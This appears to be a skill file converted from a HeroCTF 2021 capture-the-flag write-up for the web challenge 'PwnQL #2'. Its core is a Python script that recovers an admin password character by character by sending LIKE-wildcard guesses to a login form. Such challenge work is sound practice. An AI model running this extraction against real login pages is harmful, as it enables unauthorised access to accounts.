---
id: challenge-pwnql-2-9f4457
name: PwnQL #2
description: We get the same link as PwnQL#1, We need to get the password but we cannot use any sql injection since the single quotes are escaped. So we can guess the password by guessing the individual characters. To get the length we can send '\_' for each character and guess the password, ( the password length is 10 ). I wrote the following script to get the password
category: web
triggers: [pwnql 2, sql_injection, heroctf 2021, pwnql]
tools: []
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: blackviking27-ctfs-7ceab4d97745
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# PwnQL #2

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `blackviking27-ctfs-7ceab4d97745.json` (`TECH-D8EC6A0B5C6FDFD6`)
**Source validation:** `imported`

## When to use

- PwnQL #2
- sql_injection
- HeroCTF 2021

## Steps

### 1. Solution

We get the same link as PwnQL#1, We need to get the password but we cannot use any sql injection since the single quotes are escaped. So we can guess the password by guessing the individual characters. To get the length we can send '\_' for each character and guess the password, ( the password length is 10 ). I wrote the following script to get the password

```bash
import requests
import string

# flag of first challenge -> <REDACTED_FLAG>

url = "http://chall1.heroctf.fr:8080/index.php"
chars = string.printable

# Each '_' is a placeholder for a single character
flag = ''
data = {"username":"admin", "password": '' }

print("[+]Getting the password")

for i in range(10):
    for char in chars:
        print("\rTrying " + str(char) + " at " + str(i), end="")
        temp = flag
        if char not in string.whitespace and char != '%' :
            temp += char
            data["password"] = str(temp) + "%"
            # print(data)
            res = requests.post(url ,data=data)
            if "pwnQL_b4sic_0ne_129835" in res.text:
                flag = flag + char
                print("\nFound " + str(char) + " at " + str(i))
                break
print(flag)
```

## Placeholders to review

`REDACTED_FLAG`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
